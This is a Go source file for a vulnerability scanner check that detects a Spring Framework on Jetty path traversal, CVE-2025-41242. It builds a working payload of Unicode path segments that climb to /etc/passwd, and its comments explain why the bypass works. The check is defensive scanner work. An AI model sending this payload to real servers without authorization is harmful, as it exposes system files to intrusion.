package apps

import (
	"context"
	"net/http"
	"net/url"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/stack"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(SpringJettyTraversal{}) }

const ruleSpringJetty = "app.spring.cve-2025-41242"

// springGhostSegment is seven characters whose low bytes Spring's
// StringUtils.uriDecode keeps (it writes each char to a byte stream,
// dropping the high byte): 阮严灵丰丰甲来 becomes ".%u002e", which Jetty
// then resolves to "..".
const springGhostSegment = "阮严灵丰丰甲来"

// springJettyRead climbs seven levels with that segment to /etc/passwd,
// the last letter encoded (Spring's matcher decodes only a path that holds
// an escape).
var springJettyRead = "/" + strings.Repeat(springGhostSegment+"/", 7) + "etc/passw%64"

// SpringJettyTraversal checks Spring Framework on Jetty for CVE-2025-41242
// (6.1.x before 6.1.22, 6.2.x before 6.2.10, and earlier): Spring MVC's
// static resource handling decodes a path with a decoder that truncates
// characters to their low byte, so UTF-8 characters become ASCII ones its
// checks never saw, and Jetty resolves them into ../, serving any file.
//
// Where the stack doesn't rule out Java, it requests /etc/passwd through
// seven such segments, the path's raw UTF-8 sent as written (most clients
// would encode it): a passwd line is the finding. One GET request; reads
// only. Validated on Spring Framework 6.1.5 and 6.2.10 (Spring Boot 3.2.4
// and 3.5.5, on Jetty) in test/labs/spring-jetty.
type SpringJettyTraversal struct{}

func (SpringJettyTraversal) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.spring-jetty-traversal",
		Name: "Spring Framework on Jetty path traversal (CVE-2025-41242)",
		Description: "Requests /etc/passwd through path segments of UTF-8 characters that Spring's decoder truncates " +
			"to .%u002e, which Jetty resolves to ..: the file means static resources climb out. One GET request.",
		Phase:         engine.PhaseActive,
		Requires:      []engine.Requirement{stack.Needs(stack.Language, "java")},
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "spring", "java", "jetty", "traversal", "disclosure"},
		Rules:         []string{ruleSpringJetty},
	}
}

func (SpringJettyTraversal) Run(ctx context.Context, env *engine.Env) error {
	req, err := rawRequest(ctx, env, http.MethodGet, springJettyRead, "")
	if err != nil {
		return nil
	}
	ex, err := env.HTTP.Do(req)
	if err != nil {
		return nil
	}
	m := passwdLine.Find(ex.Body)
	if m == nil {
		return nil
	}
	ev := ex.Evidence()
	ev.Payload = springJettyRead
	ev.Highlight = string(m)
	ev.Data = map[string]string{"shown": "/etc/passwd was served through path segments Spring's decoder truncates to " +
		".%u002e and Jetty resolves to .."}
	env.Emit(finding.Finding{RuleID: ruleSpringJetty, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: (&url.URL{Scheme: env.Target.Scheme, Host: env.Target.Host, Path: "/"}).String(),
			Method: http.MethodGet, Parameter: "path", ParameterIn: "path"},
		Evidence: ev})
	return nil
}
